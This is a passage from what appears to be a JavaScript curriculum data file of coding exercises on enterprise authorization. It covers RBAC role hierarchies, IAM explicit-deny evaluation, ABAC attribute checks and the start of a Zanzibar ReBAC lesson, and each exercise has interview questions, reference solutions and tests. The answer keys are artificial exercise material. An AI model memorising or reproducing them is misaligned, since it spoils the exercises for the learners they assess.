          modelAnswer: "<p>Prefix wildcards silently grant future endpoints the day they ship! If <code>TRADER</code> holds <code>orders:*</code> and someone later adds <code>orders:bypass_margin</code>, every trader instantly gains bypass rights. Namespace high-risk administrative actions separately or avoid wildcards on write/admin verbs.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>hasRbacPermission(userRoles, roleGraph, requiredPermission)</code>.</p>
<ul>
  <li><code>roleGraph</code>: <code>{ [roleName]: { permissions: string[], inherits?: string[] } }</code></li>
  <li>Traverse <code>userRoles</code> with BFS using a <code>visited</code> Set so cyclic hierarchies terminate safely. Collect sorted <code>effectiveRoles</code> (only roles present in <code>roleGraph</code>).</li>
  <li>A permission entry matches <code>requiredPermission</code> if exact equality OR entry ends with <code>':*'</code> and <code>requiredPermission.startsWith(entry.slice(0, -1))</code> OR entry === <code>'*'</code>.</li>
  <li>Return <code>{ allowed: boolean, effectiveRoles: string[], matchedViaRole: string | null }</code> (checking roles in deterministic BFS discovery order).</li>
</ul>`,
      functionName: 'hasRbacPermission',
      starterCode: `/**
 * @param {string[]} userRoles
 * @param {Object} roleGraph
 * @param {string} requiredPermission
 */
function hasRbacPermission(userRoles, roleGraph, requiredPermission) {
  // Implement cycle-safe BFS hierarchical RBAC evaluator
}`,
      referenceSolution: `function hasRbacPermission(userRoles, roleGraph, requiredPermission) {
  const queue = [...(userRoles || [])];
  const visited = new Set();
  const effectiveRoles = [];
  let matchedViaRole = null;

  const matchesPerm = (held, req) => {
    if (held === '*' || held === req) return true;
    if (held.endsWith(':*') && req.startsWith(held.slice(0, -1))) return true;
    return false;
  };

  while (queue.length > 0) {
    const role = queue.shift();
    if (visited.has(role) || !Object.prototype.hasOwnProperty.call(roleGraph, role)) continue;
    visited.add(role);
    effectiveRoles.push(role);

    const def = roleGraph[role];
    if (matchedViaRole === null) {
      for (const p of def.permissions || []) {
        if (matchesPerm(p, requiredPermission)) {
          matchedViaRole = role;
          break;
        }
      }
    }
    for (const parent of def.inherits || []) {
      if (!visited.has(parent)) queue.push(parent);
    }
  }

  return {
    allowed: matchedViaRole !== null,
    effectiveRoles: effectiveRoles.sort(),
    matchedViaRole
  };
}`,
      hints: [
        'Use a <code>visited</code> Set + <code>Object.prototype.hasOwnProperty.call</code> to guard against cycles and prototype keys like <code>__proto__</code>.',
        'Match exact equality, global <code>"*"</code>, and prefix wildcards like <code>"orders:*"</code> against <code>"orders:cancel"</code>.'
      ],
      tests: [
        {
          description: 'Resolves transitive permissions across multi-tier role hierarchy',
          input: [
            ['DESK_HEAD'],
            {
              VIEWER: { permissions: ['quotes:read'] },
              TRADER: { permissions: ['orders:place'], inherits: ['VIEWER'] },
              DESK_HEAD: { permissions: ['limits:override'], inherits: ['TRADER'] }
            },
            'quotes:read'
          ],
          expected: { allowed: true, effectiveRoles: ['DESK_HEAD', 'TRADER', 'VIEWER'], matchedViaRole: 'VIEWER' }
        },
        {
          description: 'Terminates safely on cyclic role definitions without infinite loop',
          input: [
            ['ROLE_A'],
            {
              ROLE_A: { permissions: ['docs:read'], inherits: ['ROLE_B'] },
              ROLE_B: { permissions: ['docs:write'], inherits: ['ROLE_A'] }
            },
            'ledger:delete'
          ],
          expected: { allowed: false, effectiveRoles: ['ROLE_A', 'ROLE_B'], matchedViaRole: null }
        },
        {
          description: 'Supports scoped namespace wildcards such as orders:*',
          input: [
            ['OPS_LEAD'],
            { OPS_LEAD: { permissions: ['orders:*'] } },
            'orders:cancel'
          ],
          expected: { allowed: true, effectiveRoles: ['OPS_LEAD'], matchedViaRole: 'OPS_LEAD' }
        }
      ]
    },
    {
      id: 'sec-27',
      title: 'IAM Policy Evaluator (Explicit Deny Overrides Allow)',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>The Golden Evaluation Law of AWS IAM &amp; Zero-Trust Policy Engines</h4>
<p>In enterprise policy engines (AWS IAM, OPA, GCP IAM Deny Policies), permissions start in a <strong>Default-Deny (Fail-Closed)</strong> state, then aggregate across attached identity policies, resource policies, and permission boundaries:</p>
<ol>
  <li><strong>Explicit Deny Wins Always:</strong> Even one matching <code>Deny</code> statement overrides 100 matching <code>Allow</code> statements.</li>
  <li><strong>Explicit Allow:</strong> Only if zero <code>Deny</code> statements matched AND at least one <code>Allow</code> statement matches both <code>action</code> and <code>resource</code>.</li>
  <li><strong>Implicit Deny:</strong> If nothing matches either way, deny silently by default!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Combining Permission Boundaries and Access Rules Fail-Closed',
        explanation: 'Just as XPath access constraints fail closed when no matching entity access rule applies, IAM-style evaluators deny by default and let an explicit Deny override any permissive Allow.'
      },
      interviewQuestion: {
        targetFirms: 'Amazon Web Services, HashiCorp, Cloudflare, Snowflake',
        question: 'Walk through the exact AWS IAM evaluation flow when a principal has three matching Allow policies and one Deny boundary.',
        whatInterviewerExpects: 'Start at implicit deny; scan all applicable policies; an explicit Deny in any policy immediately terminates with DENY regardless of Allows; Allow succeeds only when at least one explicit Allow applies and zero explicit Denies match.',
        trapToAvoid: 'Stopping on the first matching Allow rule before checking whether later statements contain an Explicit Deny!',
        modelAnswer: '<p>Evaluation defaults to <strong>Implicit Deny</strong>. Every applicable statement matching the action and resource pattern (supporting trailing wildcard <code>*</code>) must be inspected before deciding Allow—because <strong>any Explicit Deny immediately overrides all Allows</strong>. Only with zero matching Denies and at least one matching Allow is the request granted.</p>'
      },
      beginnerGuide: [
        "<h4>Why Explicit-Deny-Overrides Policy Evaluation Exists</h4>",
        "<p>Suppose a trader belongs to the <code>EQUITIES_DESK</code> group (which allows trading) AND also has a temporary <code>SANCTION_FREEZE</code> restriction or AWS-style Permission Boundary attached. If your authorization code stops and says \"Allowed!\" the instant it finds the first matching Allow rule, the trader bypasses the freeze completely!</p>",
        "<h4>Real-World Cloud Breaches from Precedence Bugs</h4>",
        "<p>Every major enterprise IAM engine (AWS IAM, GCP Deny Policies, Open Policy Agent) follows one ironclad law: <strong>Implicit Deny by default, Explicit Deny always wins</strong>. No matter how many Allow statements match an action and resource, a single matching Explicit Deny shuts the door immediately.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Start in Implicit Deny:</strong> Assume access is forbidden until proven otherwise.</li>",
        "  <li><strong>Scan ALL matching statements:</strong> Never stop early on the first <code>Allow</code>!</li>",
        "  <li><strong>Check Explicit Deny first:</strong> If ANY statement matching the requested <code>action</code> and <code>resource</code> has <code>effect === \"Deny\"</code>, return <code>DENY</code> immediately.</li>",
        "  <li><strong>Require at least one Allow:</strong> Only if zero matching Denies exist AND at least one matching Allow exists, return <code>ALLOW</code>.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Entity Access rules are additive across Module Roles, which can accidentally over-grant if a user holds two roles where one is permissive. To enforce AWS-style Explicit Deny in Mendix, guard critical microflows with explicit block/freeze checks before checking positive role grants.",
        inFullStack: "Full-stack IAM / OPA engines evaluate every attached identity, resource, and boundary policy statement completely, giving Explicit Deny absolute precedence over any number of Allow grants.",
        mentalBridge: "Think of Explicit Deny as an emergency red veto button: 100 green Allow votes mean nothing if even 1 red Deny rule applies."
      },
      realtimeExample: {
        title: "NexusTrade Compliance Freeze & IAM Policy Evaluator",
        scenario: "Even if a trader holds <code>ALLOW trade:* on portfolio/*</code>, a compliance officer attaches an explicit <code>DENY trade:* on portfolio/frozen-*</code> policy that overrides all existing allows immediately.",
        code: [
          "export function evaluateAccessPolicies(policies, action, resource) {",
          "  let hasExplicitAllow = false;",
          "",
          "  for (const stmt of policies) {",
          "    if (!matchesGlob(stmt.action, action) || !matchesGlob(stmt.resource, resource)) {",
          "      continue;",
          "    }",
          "    if (stmt.effect === 'Deny') {",
          "      return { decision: 'DENY', reason: 'EXPLICIT_DENY', matchedId: stmt.id };",
          "    }",
          "    if (stmt.effect === 'Allow') {",
          "      hasExplicitAllow = true;",
          "    }",
          "  }",
          "",
          "  return hasExplicitAllow",
          "    ? { decision: 'ALLOW', reason: 'EXPLICIT_ALLOW' }",
          "    : { decision: 'DENY', reason: 'IMPLICIT_DENY' };",
          "}"
        ].join('\n'),
        walkthrough: "The loop never returns early on <code>Allow</code>—it records <code>hasExplicitAllow = true</code> and keeps scanning every remaining statement so any downstream <code>Deny</code> statement always overrides prior allows."
      },
      interviewQuestions: [
        {
          targetFirms: "Amazon Web Services, HashiCorp, Cloudflare, Snowflake",
          question: "Walk through the exact AWS IAM evaluation flow when a principal has three matching Allow policies and one Deny boundary.",
          whatInterviewerExpects: "Start at implicit deny; scan all applicable policies; an explicit Deny in any policy immediately terminates with DENY regardless of Allows; Allow succeeds only when at least one explicit Allow applies and zero explicit Denies match.",
          trapToAvoid: "Stopping on the first matching Allow rule before checking whether later statements contain an Explicit Deny!",
          modelAnswer: "<p>Evaluation defaults to <strong>Implicit Deny</strong>. Every applicable statement matching the action and resource pattern (supporting trailing wildcard <code>*</code>) must be inspected before deciding Allow—because <strong>any Explicit Deny immediately overrides all Allows</strong>. Only with zero matching Denies and at least one matching Allow is the request granted.</p>"
        },
        {
          targetFirms: "Amazon Web Services, HashiCorp, Cloudflare",
          question: "In AWS IAM, what happens if a role's Identity Policy allows <code>s3:*</code>, its Resource Policy allows <code>s3:GetObject</code>, AND a Permission Boundary only allows <code>s3:GetObject</code> (not <code>s3:PutObject</code>)?",
          whatInterviewerExpects: "Permission Boundaries act as an upper ceiling: an action requires BOTH an Allow in the Identity/Resource policy AND an Allow inside the Permission Boundary (AND no Explicit Deny anywhere, nor SCP block). So <code>PutObject</code> is implicitly denied!",
          trapToAvoid: "Thinking a Permission Boundary grants permissions on its own (it only caps maximum possible permissions!).",
          modelAnswer: "<p>A Permission Boundary sets the <strong>maximum ceiling</strong> without granting access by itself. The effective permission is the <em>intersection</em> of Identity Policy and Permission Boundary (minus any Explicit Deny or Org SCP). Thus <code>s3:GetObject</code> succeeds while <code>s3:PutObject</code> is implicitly denied by the boundary.</p>"
        },
        {
          targetFirms: "Snowflake, Google",
          question: "Why should policy evaluation distinguish between <code>EXPLICIT_DENY</code> and <code>IMPLICIT_DENY</code> in internal audit logs while still returning <code>403 Forbidden</code> to the client?",
          whatInterviewerExpects: "Distinguishing explicit policy blocks (e.g., compliance freeze or guardrail hit) from missing grants dramatically speeds up incident triage and misconfiguration debugging internally without leaking policy internals to attackers.",
          trapToAvoid: "Leaking full matching policy IDs or rule details inside public HTTP 403 error payloads.",
          modelAnswer: "<p>Internally logging <code>EXPLICIT_DENY (rule: SANCTION_FREEZE)</code> vs <code>IMPLICIT_DENY</code> lets security teams spot active policy violations and debug access tickets instantly—while the external HTTP response simply returns a uniform <code>403 Forbidden</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateIamPolicy(statements, request)</code>.</p>
<ul>
  <li><code>statements</code>: array of <code>{ sid: string, effect: 'Allow' | 'Deny', actions: string[], resources: string[] }</code>.</li>
  <li><code>request</code>: <code>{ action: string, resource: string }</code>.</li>
  <li>Pattern matching helper: <code>pattern === '*'</code> OR if <code>pattern.endsWith('*')</code> then <code>val.startsWith(pattern.slice(0, -1))</code> OR exact <code>pattern === val</code>.</li>
  <li>Collect matching <code>allowSids</code> and <code>denySids</code>.</li>
  <li>If <code>denySids.length &gt; 0</code> → <code>{ decision: 'DENY', reason: 'EXPLICIT_DENY', matchedStatements: denySids }</code>.</li>
  <li>Else if <code>allowSids.length &gt; 0</code> → <code>{ decision: 'ALLOW', reason: 'EXPLICIT_ALLOW', matchedStatements: allowSids }</code>.</li>
  <li>Else → <code>{ decision: 'DENY', reason: 'IMPLICIT_DENY', matchedStatements: [] }</code>.</li>
</ul>`,
      functionName: 'evaluateIamPolicy',
      starterCode: `/**
 * @param {Array<Object>} statements
 * @param {{ action: string, resource: string }} request
 */
function evaluateIamPolicy(statements, request) {
  // Implement Default-Deny + Explicit-Deny-Wins IAM evaluator
}`,
      referenceSolution: `function evaluateIamPolicy(statements, request) {
  const matchPattern = (pattern, value) => {
    if (pattern === '*' || pattern === value) return true;
    if (pattern.endsWith('*')) return value.startsWith(pattern.slice(0, -1));
    return false;
  };

  const allowSids = [];
  const denySids = [];

  for (const st of statements || []) {
    const actMatch = (st.actions || []).some(p => matchPattern(p, request.action));
    const resMatch = (st.resources || []).some(p => matchPattern(p, request.resource));
    if (actMatch && resMatch) {
      if (st.effect === 'Deny') denySids.push(st.sid);
      else if (st.effect === 'Allow') allowSids.push(st.sid);
    }
  }

  if (denySids.length > 0) {
    return { decision: 'DENY', reason: 'EXPLICIT_DENY', matchedStatements: denySids };
  }
  if (allowSids.length > 0) {
    return { decision: 'ALLOW', reason: 'EXPLICIT_ALLOW', matchedStatements: allowSids };
  }
  return { decision: 'DENY', reason: 'IMPLICIT_DENY', matchedStatements: [] };
}`,
      hints: [
        'Evaluate ALL statements before returning <code>ALLOW</code>—never short-circuit on the first <code>Allow</code>!',
        'Support exact match, <code>"*"</code>, and trailing prefix wildcards like <code>"s3:Get*"</code> or <code>"arn:nexus:ledger/*"</code>.'
      ],
      tests: [
        {
          description: 'Explicit Deny overrides earlier Allow statement cleanly',
          input: [
            [
              { sid: 'AllowAllLedger', effect: 'Allow', actions: ['ledger:*'], resources: ['ledger/*'] },
              { sid: 'DenyDeleteProd', effect: 'Deny', actions: ['ledger:Delete*'], resources: ['ledger/prod/*'] }
            ],
            { action: 'ledger:DeleteEntry', resource: 'ledger/prod/entry-9' }
          ],
          expected: { decision: 'DENY', reason: 'EXPLICIT_DENY', matchedStatements: ['DenyDeleteProd'] }
        },
        {
          description: 'Allows matching wildcard read when no Deny applies',
          input: [
            [
              { sid: 'AllowLedgerRead', effect: 'Allow', actions: ['ledger:Get*', 'ledger:List*'], resources: ['ledger/prod/*'] },
              { sid: 'DenyDeleteProd', effect: 'Deny', actions: ['ledger:Delete*'], resources: ['ledger/prod/*'] }
            ],
            { action: 'ledger:GetEntry', resource: 'ledger/prod/entry-9' }
          ],
          expected: { decision: 'ALLOW', reason: 'EXPLICIT_ALLOW', matchedStatements: ['AllowLedgerRead'] }
        },
        {
          description: 'Defaults to IMPLICIT_DENY when no statement matches',
          input: [
            [{ sid: 'AllowReports', effect: 'Allow', actions: ['reports:Read'], resources: ['reports/*'] }],
            { action: 'treasury:WireTransfer', resource: 'treasury/main' }
          ],
          expected: { decision: 'DENY', reason: 'IMPLICIT_DENY', matchedStatements: [] }
        }
      ]
    },
    {
      id: 'sec-28',
      title: 'Context-Aware ABAC Policy Engine (Clearance, Dept & Risk)',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Going Beyond Static Roles with Attribute-Based Access Control (ABAC)</h4>
<p>Static RBAC answers "Is Bob an Analyst?" but cannot answer "Can Bob view Confidential M&amp;A Doc #44 right now?" <strong>ABAC (NIST SP 800-162)</strong> evaluates dynamic attributes across four axes: <strong>Subject</strong> (clearance level, department, active status), <strong>Resource</strong> (data classification 1–4, owner department), <strong>Action</strong>, and <strong>Environment</strong> (MFA verification, geo-location, anomaly risk score).</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: XPath Entity Access Constraints + Microflow Context Checks',
        explanation: 'Mendix XPath rules comparing [%CurrentUser%] department or ownership attributes against entity fields represent native ABAC enforcement right inside database queries.'
      },
      interviewQuestion: {
        targetFirms: 'Palantir, CrowdStrike, Microsoft, Stripe',
        question: 'When does RBAC break down into "role explosion" and how does ABAC solve it cleanly?',
        whatInterviewerExpects: 'Combining departments x clearance tiers x regions creates thousands of static roles (EU_FINANCE_L3_TRADER). ABAC composes orthogonal attributes cleanly via rules without minting Cartesian-product roles.',
        trapToAvoid: 'Evaluating environment checks (MFA, risk score) independently without collecting deterministic failure reasons for audit logging.',
        modelAnswer: '<p>RBAC suffers <strong>role explosion</strong> whenever permissions depend on ownership, data sensitivity, department, or runtime risk context. <strong>ABAC</strong> keeps roles coarse while enforcing runtime predicates combining subject clearance, owning department match, strong MFA verification for high classification, and real-time geo/risk thresholds.</p>'
      },
      beginnerGuide: [
        "<h4>Why Attribute-Based Access Control (ABAC) Exists</h4>",
        "<p>Static roles work until business rules get nuanced: \"A Senior Analyst can read Confidential M&amp;A documents ONLY if the document belongs to their own department, the analyst completed hardware MFA, AND their session risk score is low.\" Trying to express that in RBAC forces thousands of fragile combinatorial roles like <code>US_EQUITIES_L3_MFA_LOWRISK_ANALYST</code> (<strong>role explosion</strong>).</p>",
        "<h4>Real-World Breaches Without Context-Aware Checks</h4>",
        "<p>Even if a user legitimately holds the <code>ANALYST</code> role, letting them download Top-Secret M&amp;A files from an unfamiliar Tor exit node without MFA or across department boundaries violates insider-threat and GDPR/FINRA isolation controls.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Evaluate four attribute axes (NIST SP 800-162):</strong> Subject (clearance, department, active), Resource (classification, owner department), Action, and Environment (MFA verified, risk score, business hours).</li>",
        "  <li><strong>Keep coarse RBAC + layer ABAC predicates:</strong> Verify active status, subject clearance &gt;= resource classification, department match (unless explicit cross-dept clearance), MFA for sensitive tiers, and acceptable risk score.</li>",
        "  <li><strong>Collect deterministic failure reasons:</strong> Record every violated predicate for clear audit trails instead of failing blindly.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Entity Access XPath constraints like <code>[Department = $CurrentUser/Department and Classification &lt;= $CurrentUser/Clearance]</code> implement native database-enforced ABAC, supplemented by Microflow checks on session risk or MFA status.",
        inFullStack: "Full-stack TypeScript/OPA Policy Decision Points (PDPs) evaluate structured Subject, Resource, and Environment attribute predicates cleanly in code and pass validated scope filters down to PostgreSQL.",
        mentalBridge: "RBAC asks \"What is your job title?\" ABAC asks \"Who are you, what sensitivity is this record, and how trustworthy is your current request context?\""
      },
      realtimeExample: {
        title: "NexusTrade M&A Research Document ABAC Policy Guard",
        scenario: "When an analyst opens a confidential deal memo on NexusTrade, the ABAC PDP checks clearance tier, department alignment, step-up MFA, and real-time risk score before releasing the document.",
        code: [
          "export function checkResearchDocAbac(subject, doc, env) {",
          "  const reasons = [];",
          "  if (!subject.active) reasons.push('INACTIVE_SUBJECT');",
          "  if (subject.clearance < doc.classification) reasons.push('INSUFFICIENT_CLEARANCE');",
          "  if (doc.restrictedToDept && subject.department !== doc.department) {",
          "    reasons.push('DEPARTMENT_MISMATCH');",
          "  }",
          "  if (doc.classification >= 3 && !env.mfaVerified) reasons.push('MFA_REQUIRED');",
          "  if (env.riskScore > 70) reasons.push('HIGH_RISK_CONTEXT');",
          "",
          "  return { allowed: reasons.length === 0, reasons };",
          "}"
        ].join('\n'),
        walkthrough: "Notice how collecting all violated predicates into <code>reasons</code> makes security audit logs crystal clear (showing exact policy failures like <code>[\"MFA_REQUIRED\", \"HIGH_RISK_CONTEXT\"]</code>) while keeping the final decision cleanly fail-closed."
      },
      interviewQuestions: [
        {
          targetFirms: "Palantir, CrowdStrike, Microsoft, Stripe",
          question: "When does RBAC break down into \"role explosion\" and how does ABAC solve it cleanly?",
          whatInterviewerExpects: "Combining departments x clearance tiers x regions creates thousands of static roles (EU_FINANCE_L3_TRADER). ABAC composes orthogonal attributes cleanly via rules without minting Cartesian-product roles.",
          trapToAvoid: "Evaluating environment checks (MFA, risk score) independently without collecting deterministic failure reasons for audit logging.",
          modelAnswer: "<p>RBAC suffers <strong>role explosion</strong> whenever permissions depend on ownership, data sensitivity, department, or runtime risk context. <strong>ABAC</strong> keeps roles coarse while enforcing runtime predicates combining subject clearance, owning department match, strong MFA verification for high classification, and real-time geo/risk thresholds.</p>"
        },
        {
          targetFirms: "Palantir, CrowdStrike, Microsoft",
          question: "What is the biggest performance challenge when moving from RBAC to ABAC on list endpoints (like \"show me all 50 documents I can read\"), and how do you solve it?",
          whatInterviewerExpects: "Running an external ABAC engine row-by-row over 10,000 records causes N+1 latency or breaks SQL pagination. Solve via Partial Evaluation (OPA compiles ABAC conditions into SQL <code>WHERE</code> predicates pushed straight to PostgreSQL!).",
          trapToAvoid: "Fetching 10,000 rows from PostgreSQL into Node.js memory and filtering with <code>evaluateAbacAccess</code> before paginating.",
          modelAnswer: "<p>Calling an external ABAC PDP per row breaks pagination and kills latency. Production systems use <strong>Partial Evaluation</strong> (e.g., OPA Compile API or policy-to-SQL translation) to compile subject/environment constants into a dynamic SQL <code>WHERE classification &lt;= $1 AND department = $2</code> predicate executed directly inside PostgreSQL.</p>"
        },
        {
          targetFirms: "Stripe, Google",
          question: "Why must ABAC policies treat missing/undefined attributes as fail-closed denials rather than skipped checks?",
          whatInterviewerExpects: "If <code>doc.classification</code> or <code>subject.clearance</code> is <code>undefined</code> in JS, <code>undefined &lt; undefined</code> evaluates to <code>false</code>—accidentally letting an unconfigured request bypass clearance checks!",
          trapToAvoid: "Comparing possibly <code>undefined</code> numeric attributes with <code>&lt;</code> or <code>&gt;</code> without explicit type/presence validation.",
          modelAnswer: "<p>In JavaScript, <code>undefined &lt; 3</code> is <code>false</code>! If a malformed payload omits <code>subject.clearance</code> or <code>doc.classification</code>, a naive threshold comparison silently passes. Always assert required attributes are valid finite numbers/booleans first and fail closed when missing.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateAbacAccess(subject, resource, env)</code>.</p>
<ul>
  <li><code>subject</code>: <code>{ active: boolean, clearance: number, department: string }</code></li>
  <li><code>resource</code>: <code>{ classification: number, ownerDepartment: string }</code> (1=Public, 2=Internal, 3=Confidential, 4=Restricted)</li>
  <li><code>env</code>: <code>{ mfaVerified: boolean, countryCode: string, blockedCountries: string[], riskScore: number }</code></li>
  <li>Evaluate all checks and collect failed checks in deterministic order:
    <ol>
      <li><code>!subject.active</code> → push <code>'SUBJECT_INACTIVE'</code></li>
      <li><code>subject.clearance &lt; resource.classification</code> → push <code>'INSUFFICIENT_CLEARANCE'</code></li>
      <li>If <code>resource.classification &gt;= 3</code> and <code>subject.department !== resource.ownerDepartment</code> → push <code>'DEPARTMENT_MISMATCH'</code></li>
      <li>If <code>resource.classification &gt;= 3</code> and <code>!env.mfaVerified</code> → push <code>'MFA_REQUIRED_FOR_CONFIDENTIAL'</code></li>
      <li>If <code>(env.blockedCountries || []).includes(env.countryCode)</code> → push <code>'BLOCKED_GEO_LOCATION'</code></li>
      <li>If <code>env.riskScore &gt;= 80</code> → push <code>'HIGH_SESSION_RISK'</code></li>
    </ol>
  </li>
  <li>Return <code>{ decision: failedChecks.length === 0 ? 'ALLOW' : 'DENY', failedChecks }</code>.</li>
</ul>`,
      functionName: 'evaluateAbacAccess',
      starterCode: `/**
 * @param {Object} subject
 * @param {Object} resource
 * @param {Object} env
 */
function evaluateAbacAccess(subject, resource, env) {
  // Implement multi-attribute ABAC evaluator
}`,
      referenceSolution: `function evaluateAbacAccess(subject, resource, env) {
  const failedChecks = [];
  if (!subject || !subject.active) failedChecks.push('SUBJECT_INACTIVE');
  if (!subject || !resource || subject.clearance < resource.classification) failedChecks.push('INSUFFICIENT_CLEARANCE');
  if (resource && resource.classification >= 3) {
    if (!subject || subject.department !== resource.ownerDepartment) failedChecks.push('DEPARTMENT_MISMATCH');
    if (!env || !env.mfaVerified) failedChecks.push('MFA_REQUIRED_FOR_CONFIDENTIAL');
  }
  if (env && Array.isArray(env.blockedCountries) && env.blockedCountries.includes(env.countryCode)) {
    failedChecks.push('BLOCKED_GEO_LOCATION');
  }
  if (!env || env.riskScore >= 80) {
    failedChecks.push('HIGH_SESSION_RISK');
  }
  return {
    decision: failedChecks.length === 0 ? 'ALLOW' : 'DENY',
    failedChecks
  };
}`,
      hints: [
        'Collect ALL failing predicates into <code>failedChecks</code> rather than short-circuiting so security audit logs explain every policy violation.',
        'Gate Confidential (classification &gt;= 3) data on both department match and MFA verification.'
      ],
      tests: [
        {
          description: 'Allows Confidential clearance-3 Finance lead with MFA and low risk score',
          input: [
            { active: true, clearance: 3, department: 'TREASURY' },
            { classification: 3, ownerDepartment: 'TREASURY' },
            { mfaVerified: true, countryCode: 'IN', blockedCountries: ['KP'], riskScore: 12 }
          ],
          expected: { decision: 'ALLOW', failedChecks: [] }
        },
        {
          description: 'Flags both missing MFA and cross-department access on Confidential data',
          input: [
            { active: true, clearance: 4, department: 'ENG' },
            { classification: 3, ownerDepartment: 'TREASURY' },
            { mfaVerified: false, countryCode: 'US', blockedCountries: ['KP'], riskScore: 20 }
          ],
          expected: { decision: 'DENY', failedChecks: ['DEPARTMENT_MISMATCH', 'MFA_REQUIRED_FOR_CONFIDENTIAL'] }
        },
        {
          description: 'Denies high-risk geo session on Internal resource cleanly',
          input: [
            { active: true, clearance: 2, department: 'OPS' },
            { classification: 2, ownerDepartment: 'TREASURY' },
            { mfaVerified: false, countryCode: 'KP', blockedCountries: ['KP'], riskScore: 95 }
          ],
          expected: { decision: 'DENY', failedChecks: ['BLOCKED_GEO_LOCATION', 'HIGH_SESSION_RISK'] }
        }
      ]
    },
    {
      id: 'sec-29',
      title: 'Google Zanzibar ReBAC Relationship Graph Engine',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Expert',
      xp: 200,
      conceptExplanation: `<h4>Relationship-Based Access Control (ReBAC) &amp; Tuples (Zanzibar / SpiceDB / OpenFGA)</h4>
<p>Google Drive, GitHub, Figma, and Notion share millions of nested folders, teams, and documents. Modeling "Bob can view Doc 99 because Doc 99 is inside Folder 7, and Folder 7 is owned by Group Eng, and Bob is a member of Group Eng" uses <strong>ReBAC Relationship Tuples</strong>: <code>object#relation@subject</code>!</p>
<p>Evaluating <code>Check(user:bob, viewer, doc:99)</code> runs a graph search combining:</p>
<ul>
  <li><strong>Direct Tuple Match:</strong> Is <code>doc:99#viewer@user:bob</code> present?</li>
  <li><strong>Relation Rewrites (Hierarchy on Same Object):</strong> In schema <code>viewer &lt;- editor &lt;- owner</code>, being an <code>owner</code> implies <code>editor</code> and <code>viewer</code>!</li>
  <li><strong>Tuple-to-Userset (Parent Inheritance):</strong> If <code>doc:99#parent@folder:7</code>, walk up to check <code>viewer</code> on <code>folder:7</code>!</li>
  <li><strong>Userset Indirection (Group Membership):</strong> If <code>folder:7#viewer@group:eng#member</code>, check <code>(user:bob, member, group:eng)</code>!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Multi-Hop Association Traversal in Entity XPath Security',
        explanation: 'Walking Workspace -> Folder -> Document -> TeamMember associations in Mendix XPath constraints mirrors ReBAC tuple traversal; ReBAC externalizes that graph into an ultra-fast Zanzibar Check engine.'
      },
      interviewQuestion: {
        targetFirms: 'Google, Carta, AuthZed, Figma',
        question: 'Design how Google Zanzibar answers Check(subject, relation, object) across nested folders, groups, and permission rewrites without N+1 database bottlenecks.',
        whatInterviewerExpects: 'Tuple storage (object#relation@subject), recursive/BFS graph traversal over direct matches, relation rewrites (owner->editor->viewer), usersets (group#member), and parent tuple-to-userset arrows, bounded by visited tracking and zookie snapshot consistency.',
        trapToAvoid: 'Forgetting cycle detection on nested user groups (Group A includes Group B includes Group A) or omitting relation inheritance.',
        modelAnswer: '<p>Zanzibar stores fine-grained authorization facts as <code>object#relation@subject</code> tuples. A <code>Check</code> request traverses a graph expanding three edges: (1) higher relations on the same object (<code>owner -&gt; editor -&gt; viewer</code>), (2) userset indirection (<code>group:eng#member</code>), and (3) parent tuple-to-userset links (<code>parent -&gt; viewer</code>). Tracking visited <code>(object, relation)</code> pairs prevents cycles in nested groups.</p>'
      },
      beginnerGuide: [
        "<h4>Why Google Zanzibar / ReBAC Exists</h4>",
        "<p>Think about Google Drive, GitHub, or Figma: Alice shares Folder A with the <code>Engineering</code> team; Bob is a member of <code>Frontend</code>, which is nested inside <code>Engineering</code>; and Document X lives inside Folder A. Can Bob edit Document X? Neither simple RBAC nor flat ABAC expresses nested organizational graphs and document sharing cleanly!</p>",
        "<h4>Real-World Problems Solved by Relationship Graphs</h4>",
        "<p>Hardcoding multi-table SQL joins across teams, nested folders, and direct user shares creates brittle N+1 queries and subtle permission drift between services. <strong>Relationship-Based Access Control (ReBAC)</strong> models every permission fact as a simple tuple: <code>object#relation@subject</code>—and answers <code>Check(subject, relation, object)</code> in milliseconds.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Store relationship tuples:</strong> Facts look like <code>doc:Q4#parent@folder:finance</code>, <code>folder:finance#editor@group:analysts#member</code>, <code>group:analysts#member@user:bob</code>.</li>",
        "  <li><strong>Traverse three edge types during <code>Check</code>:</strong>",
        "    <ul>",
        "      <li><em>Direct match:</em> Does <code>object#relation@subject</code> exist directly?</li>",
        "      <li><em>Relation rewrites:</em> Does a higher role imply this one (<code>owner -&gt; editor -&gt; viewer</code>)?</li>",
        "      <li><em>Userset &amp; Parent indirection:</em> Follow group memberships (<code>group:X#member</code>) and parent containers (<code>parent -&gt; viewer</code>).</li>",
        "    </ul>",
        "  </li>",
        "  <li><strong>Guard against cycles:</strong> Track visited <code>(object, relation, subject)</code> states so cyclic group nesting never loops forever.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Entity Access XPath traverses multi-hop associations like <code>[Workspace/Folder/Document_Team/Team_Account = $CurrentUser]</code> directly inside generated SQL queries—which works nicely inside a monolith, yet struggles across decoupled microservices.",
        inFullStack: "Decoupled architectures use Zanzibar-inspired ReBAC engines (AuthZed SpiceDB, OpenFGA) storing compact relationship tuples and answering <code>Check()</code> across distributed services with consistent snapshot tokens (zookies).",
        mentalBridge: "ReBAC takes Mendix's association-path XPath security and turns it into a dedicated, ultra-fast distributed graph service shared by every microservice."
      },
      realtimeExample: {
